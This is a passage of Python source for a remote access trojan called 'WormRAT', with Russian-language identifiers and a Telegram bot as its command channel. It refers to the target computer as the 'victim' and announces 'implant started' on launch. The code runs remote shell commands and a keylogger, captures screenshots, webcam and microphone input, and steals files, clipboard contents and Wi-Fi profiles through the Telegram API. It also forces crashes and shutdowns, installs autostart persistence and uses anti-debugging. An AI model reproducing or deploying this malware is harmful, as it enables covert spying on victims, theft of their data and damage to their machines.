        tg_отправить("🎛 <b>Эффекты</b>", кб_эффекты())
        return
    if данные == "clip":
        tg_отправить("📋 <b>Буфер</b>", кб_буфер())
        return

    if данные == "shot":
        img = сделать_скриншот()
        if img:
            tg_отправить_фото(img, "📸 Скриншот", rkb_главная())
        else:
            tg_отправить("❌ Не удалось сделать скриншот", rkb_главная())
        return
    if данные == "cam":
        img = сделать_фото_с_вебки()
        if img:
            tg_отправить_фото(img, "📷 Вебка", rkb_главная())
        else:
            tg_отправить("❌ Камера недоступна", rkb_главная())
        return
    if данные == "audio":
        tg_отправить("🎤 Выбери длительность:", кб_звук())
        return
    if данные.startswith("audio_"):
        if данные == "audio_custom":
            СОСТОЯНИЕ["ожидание"] = "audio_custom"
            tg_отправить("✏️ Введи длительность в секундах (1-120):", кб_назад())
            return
        сек = int(данные.split("_")[1])
        _записать_и_отправить(сек)
        return
    if данные == "sys":
        инфо = инфо_о_пк()
        tg_отправить(
            f"<pre>{html.escape(json.dumps(инфо, indent=2, ensure_ascii=False))}</pre>",
            rkb_главная())
        return
    if данные == "shell":
        СОСТОЯНИЕ["ожидание"] = "shell"
        tg_отправить("⌨️ Отправь команду:", кб_назад())
        return

    if данные == "cmd_help":
        tg_отправить(
            "🖥 <b>CMD</b>\n\n"
            "Кнопка «🖥 CMD» внизу — откроет окно cmd на жертве.\n"
            "Кнопка «⌨️ Команда» — выполнит команду и вернёт вывод.\n\n"
            "Примеры команд:\n"
            "<code>ipconfig</code>\n"
            "<code>dir C:\\</code>\n"
            "<code>tasklist</code>\n"
            "<code>whoami</code>\n"
            "<code>systeminfo</code>",
            кб_cmd())
        return
    if данные == "cmd_open":
        tg_отправить(открыть_cmd(), кб_cmd())
        return

    if данные == "ls":
        СОСТОЯНИЕ["ожидание"] = "ls"
        tg_отправить("📂 Введи путь (или пусто):", кб_назад())
        return
    if данные == "cd":
        СОСТОЯНИЕ["ожидание"] = "cd"
        tg_отправить("⬆️ Введи путь:", кб_назад())
        return
    if данные == "download":
        СОСТОЯНИЕ["ожидание"] = "download"
        tg_отправить("⬇️ Введи путь к файлу:", кб_назад())
        return
    if данные == "upload":
        СОСТОЯНИЕ["ожидание"] = "upload_path"
        tg_отправить("⬆️ Введи путь на цели:", кб_назад())
        return
    if данные == "rm":
        СОСТОЯНИЕ["ожидание"] = "rm"
        tg_отправить("🗑 Введи путь для удаления:", кб_назад())
        return
    if данные == "mkdir":
        СОСТОЯНИЕ["ожидание"] = "mkdir"
        tg_отправить("📁 Введи путь для создания:", кб_назад())
        return
    if данные == "search":
        СОСТОЯНИЕ["ожидание"] = "search"
        tg_отправить("🔍 Введи маску (например .txt):", кб_назад())
        return
    if данные == "drives":
        tg_отправить(f"<pre>{html.escape(список_дисков())}</pre>", кб_файлы())
        return

    if данные == "mouse_click":
        tg_отправить(клик_мыши("левая"), кб_управление())
        return
    if данные == "mouse_right":
        tg_отправить(клик_правой(), кб_управление())
        return
    if данные == "mouse_move":
        СОСТОЯНИЕ["ожидание"] = "mouse_move"
        tg_отправить("🖱 Введи x,y (например 500,300):", кб_назад())
        return
    if данные == "lock_mouse_on":
        tg_отправить(блокировать_мышь(True), кб_управление())
        return
    if данные == "lock_mouse_off":
        tg_отправить(блокировать_мышь(False), кб_управление())
        return
    if данные == "lock_kb_on":
        tg_отправить(блокировать_клаву(True), кб_управление())
        return
    if данные == "lock_kb_off":
        tg_отправить(блокировать_клаву(False), кб_управление())
        return
    if данные == "kb_type":
        СОСТОЯНИЕ["ожидание"] = "kb_type"
        tg_отправить("⌨️ Введи текст для печати:", кб_назад())
        return

    if данные == "keylog_start":
        tg_отправить(кейлог_старт(), кб_кейлоггер())
        return
    if данные == "keylog_stop":
        buf = кейлог_стоп()
        tg_отправить(
            f"🔑 Кейлоггер:\n<pre>{html.escape(buf[-4000:]) or '(пусто)'}</pre>",
            кб_кейлоггер())
        return

    if данные == "lock_screen":
        tg_отправить(заблокировать_экран(), кб_система())
        return
    if данные == "shutdown":
        tg_отправить(выключить_пк(), кб_система())
        return
    if данные == "reboot":
        tg_отправить(перезагрузить_пк(), кб_система())
        return
    if данные == "cancel_shutdown":
        tg_отправить(отменить_выключение(), кб_система())
        return
    if данные == "sleep":
        tg_отправить(сон(), кб_система())
        return
    if данные == "monitor_off":
        tg_отправить(выключить_монитор(), кб_система())
        return
    if данные == "cdrom_open":
        tg_отправить(открыть_cd(), кб_система())
        return
    if данные == "bsod":
        tg_отправить(bsod(), кб_система())
        return
    if данные == "persist":
        tg_отправить(автозапуск(), кб_система())
        return
    if данные == "unpersist":
        tg_отправить(убрать_автозапуск(), кб_система())
        return
    if данные == "startup_list":
        tg_отправить(f"<pre>{html.escape(список_автозагрузки())}</pre>", кб_система())
        return
    if данные == "uninstall":
        самоудаление()
        return

    if данные == "netstat":
        tg_отправить(f"<pre>{html.escape(netstat())}</pre>", кб_сеть())
        return
    if данные == "wifi":
        tg_отправить(f"<pre>{html.escape(wifi_профили())}</pre>", кб_сеть())
        return
    if данные == "wifi_current":
        tg_отправить(f"<pre>{html.escape(wifi_текущий())}</pre>", кб_сеть())
        return
    if данные == "ipconfig":
        tg_отправить(f"<pre>{html.escape(ipconfig())}</pre>", кб_сеть())
        return
    if данные == "browsers":
        tg_отправить(f"<pre>{html.escape(браузеры())}</pre>", кб_сеть())
        return
    if данные == "installed":
        tg_отправить(
            f"<pre>{html.escape(установленные_программы())}</pre>", кб_сеть())
        return
    if данные == "users":
        tg_отправить(f"<pre>{html.escape(пользователи())}</pre>", кб_сеть())
        return
    if данные == "ports":
        tg_отправить(f"<pre>{html.escape(порты())}</pre>", кб_сеть())
        return

    if данные == "msg":
        СОСТОЯНИЕ["ожидание"] = "msg"
        tg_отправить("💬 Введи текст сообщения:", кб_назад())
        return
    if данные == "beep":
        tg_отправить(писк(), кб_эффекты())
        return
    if данные == "wallpaper":
        СОСТОЯНИЕ["ожидание"] = "wallpaper"
        tg_отправить("🖼 Введи путь к картинке:", кб_назад())
        return
    if данные == "open_url":
        СОСТОЯНИЕ["ожидание"] = "open_url"
        tg_отправить("🌐 Введи URL:", кб_назад())
        return
    if данные == "volume":
        СОСТОЯНИЕ["ожидание"] = "volume"
        tg_отправить("🔊 Введи уровень 0-100 (или пусто — показать):", кб_назад())
        return
    if данные == "brightness":
        СОСТОЯНИЕ["ожидание"] = "brightness"
        tg_отправить("🔆 Введи уровень 0-100 (или пусто — показать):", кб_назад())
        return
    if данные == "speak":
        СОСТОЯНИЕ["ожидание"] = "speak"
        tg_отправить("🗣 Введи текст для озвучки:", кб_назад())
        return

    if данные == "clipboard_get":
        tg_отправить(
            f"📋 Буфер:\n<pre>{html.escape(получить_буфер())}</pre>",
            кб_буфер())
        return
    if данные == "clipboard_set":
        СОСТОЯНИЕ["ожидание"] = "clipboard_set"
        tg_отправить("📤 Введи текст для буфера:", кб_назад())
        return
    if данные == "clipboard_clear":
        tg_отправить(очистить_буфер(), кб_буфер())
        return

# ============================================================
# ОБРАБОТКА ТЕКСТА
# ============================================================
def обработать_текст(текст):
    т = текст.strip()
    if т == "📸 Скриншот":
        img = сделать_скриншот()
        tg_отправить_фото(img, "📸 Скриншот", rkb_главная()) if img else tg_отправить("❌ Не удалось", rkb_главная())
        return
    if т == "📷 Вебка":
        img = сделать_фото_с_вебки()
        tg_отправить_фото(img, "📷 Вебка", rkb_главная()) if img else tg_отправить("❌ Камера недоступна", rkb_главная())
        return
    if т == "🎤 Звук":
        tg_отправить("🎤 Выбери длительность:", кб_звук())
        return
    if т == "💻 Инфо":
        инфо = инфо_о_пк()
        tg_отправить(f"<pre>{html.escape(json.dumps(инфо, indent=2, ensure_ascii=False))}</pre>", rkb_главная())
        return
    if т == "📁 Файлы":
        tg_отправить("📁 <b>Файлы</b>", кб_файлы())
        return
    if т == "⌨️ Команда":
        СОСТОЯНИЕ["ожидание"] = "cmd"
        tg_отправить("⌨️ Введи CMD-команду:", кб_назад())
        return
    if т == "🖥 CMD":
        tg_отправить("🖥 <b>CMD</b>", кб_cmd())
        return
    if т == "🖱 Управление":
        tg_отправить("🖱 <b>Управление</b>", кб_управление())
        return
    if т == "🔑 Кейлоггер":
        tg_отправить("🔑 <b>Кейлоггер</b>", кб_кейлоггер())
        return
    if т == "⚙️ Система":
        tg_отправить("⚙️ <b>Система</b>", кб_система())
        return
    if т == "🌐 Сеть":
        tg_отправить("🌐 <b>Сеть</b>", кб_сеть())
        return
    if т == "🎛 Эффекты":
        tg_отправить("🎛 <b>Эффекты</b>", кб_эффекты())
        return
    if т == "📋 Буфер":
        tg_отправить("📋 <b>Буфер</b>", кб_буфер())
        return
    if т == "🧹 Очистить":
        tg_отправить("🧹 Очищено", {"remove_keyboard": True})
        return
    if т == "🔄 Меню":
        tg_отправить("🐛 <b>WormRAT</b>\nВыбери раздел:", rkb_главная())
        return

    ожидание = СОСТОЯНИЕ.get("ожидание")
    СОСТОЯНИЕ["ожидание"] = None

    if ожидание == "shell":
        tg_отправить(f"<pre>{html.escape(выполнить_команду(текст))}</pre>", rkb_главная())
        return
    if ожидание == "cmd":
        tg_отправить(f"<pre>{html.escape(выполнить_cmd(текст))}</pre>", rkb_главная())
        return
    if ожидание == "ls":
        tg_отправить(f"<pre>{html.escape(список_файлов(текст))}</pre>", кб_файлы())
        return
    if ожидание == "cd":
        tg_отправить(f"<pre>{html.escape(перейти_в_папку(текст))}</pre>", кб_файлы())
        return
    if ожидание == "rm":
        tg_отправить(удалить_файл(текст), кб_файлы())
        return
    if ожидание == "mkdir":
        tg_отправить(создать_папку(текст), кб_файлы())
        return
    if ожидание == "search":
        tg_отправить(f"<pre>{html.escape(поиск_файлов(текст))}</pre>", кб_файлы())
        return
    if ожидание == "download":
        данные = скачать_файл(текст)
        if данные:
            tg_отправить_документ(данные, os.path.basename(текст), f"⬇️ {html.escape(текст)}", кб_файлы())
        else:
            tg_отправить(f"❌ Не смог скачать {html.escape(текст)}", кб_файлы())
        return
    if ожидание == "upload_path":
        СОСТОЯНИЕ["путь_загрузки"] = текст
        СОСТОЯНИЕ["ожидание"] = "upload_file"
        tg_отправить("⬆️ Теперь отправь файл (документ):", кб_назад())
        return
    if ожидание == "upload_file":
        СОСТОЯНИЕ["ожидание"] = "upload_file"
        tg_отправить("⬆️ Жду файл (документ), не текст.", кб_назад())
        return
    if ожидание == "kb_type":
        tg_отправить(ввести_текст(текст), кб_управление())
        return
    if ожидание == "mouse_move":
        try:
            x, y = текст.split(",")
            tg_отправить(двигать_мышь(x.strip(), y.strip()), кб_управление())
        except Exception:
            tg_отправить("❌ Формат: x,y", кб_управление())
        return
    if ожидание == "msg":
        tg_отправить(показать_окно(текст), кб_эффекты())
        return
    if ожидание == "wallpaper":
        tg_отправить(сменить_обои(текст), кб_эффекты())
        return
    if ожидание == "open_url":
        tg_отправить(открыть_url(текст), кб_эффекты())
        return
    if ожидание == "volume":
        tg_отправить(громкость(текст if текст.strip() else None), кб_эффекты())
        return
    if ожидание == "brightness":
        tg_отправить(яркость(текст if текст.strip() else None), кб_эффекты())
        return
    if ожидание == "speak":
        tg_отправить(сказать(текст), кб_эффекты())
        return
    if ожидание == "audio_custom":
        try:
            сек = int(текст.strip())
            if 1 <= сек <= 120:
                _записать_и_отправить(сек)
            else:
                tg_отправить("❌ 1-120", кб_звук())
        except Exception:
            tg_отправить("❌ Число", кб_звук())
        return
    if ожидание == "clipboard_set":
        tg_отправить(установить_буфер(текст), кб_буфер())
        return

    tg_отправить("❔ Не понял. /start — меню", rkb_главная())

# ============================================================
# ЗАГРУЗКА ФАЙЛА
# ============================================================
def обработать_документ(doc):
    if СОСТОЯНИЕ.get("ожидание") != "upload_file":
        tg_отправить("❔ Сейчас не жду файл. Нажми «Загрузить» и укажи путь.", rkb_главная())
        return
    file_id = doc.get("file_id")
    r = _tg_вызов("getFile", {"file_id": file_id})
    if not r.get("ok"):
        tg_отправить("❌ Не удалось получить файл", кб_файлы())
        return
    file_path = r["result"]["file_path"]
    url = f"https://api.telegram.org/file/bot{ТОКЕН}/{file_path}"
    try:
        данные = urllib.request.urlopen(url, timeout=60, context=_SSL_CTX).read()
    except Exception as e:
        tg_отправить(f"❌ Ошибка скачивания: {html.escape(str(e))}", кб_файлы())
        return
    цель = СОСТОЯНИЕ.get("путь_загрузки") or "C:\\Users\\Public\\uploaded.bin"
    res = загрузить_файл(цель, данные)
    СОСТОЯНИЕ["путь_загрузки"] = None
    СОСТОЯНИЕ["ожидание"] = None
    tg_отправить(f"⬆️ {html.escape(res)} → {html.escape(цель)}", кб_файлы())

# ============================================================
# ОПРОС TELEGRAM
# ============================================================
_ПАПКА_ДАННЫХ = _папка_данных()
_ФАЙЛ_OFFSET = os.path.join(_ПАПКА_ДАННЫХ, "worm_offset.txt")

def _загрузить_offset():
    try:
        with open(_ФАЙЛ_OFFSET, "r", encoding="utf-8") as f:
            return int(f.read().strip())
    except Exception:
        return 0

def _сохранить_offset(offset):
    try:
        with open(_ФАЙЛ_OFFSET, "w", encoding="utf-8") as f:
            f.write(str(offset))
    except Exception:
        pass

def цикл_опроса():
    offset = _загрузить_offset()
    while True:
        try:
            r = _tg_вызов("getUpdates", {
                "offset": offset + 1,
                "timeout": ТАЙМАУТ_ОПРОСА,
                "allowed_updates": json.dumps(["message", "callback_query"]),
            })
            if not r.get("ok"):
                time.sleep(2)
                continue
            for upd in r.get("result", []):
                offset = max(offset, upd.get("update_id", 0))
                _сохранить_offset(offset)
                if "callback_query" in upd:
                    try:
                        обработать_кнопку(upd["callback_query"])
                    except Exception as e:
                        print("[!] кнопка:", e)
                elif "message" in upd:
                    msg = upd["message"]
                    if "document" in msg:
                        try:
                            обработать_документ(msg["document"])
                        except Exception as e:
                            print("[!] документ:", e)
                        continue
                    текст = msg.get("text", "")
                    if текст == "/start":
                        tg_отправить("🐛 <b>WormRAT</b>\nВыбери раздел:", rkb_главная())
                    elif текст:
                        try:
                            обработать_текст(текст)
                        except Exception as e:
                            print("[!] текст:", e)
        except Exception as e:
            print("[!] опрос:", e)
            time.sleep(3)

# ============================================================
# ЗАПУСК
# ============================================================
def main():
    _анти_отладка()
    _уведомить_старт()
    tg_отправить("🟢 <b>Имплант запущен</b>\n/start — меню", rkb_главная())
    try:
        автозапуск()
    except Exception:
        pass
    цикл_опроса()

if __name__ == "__main__":
    main()
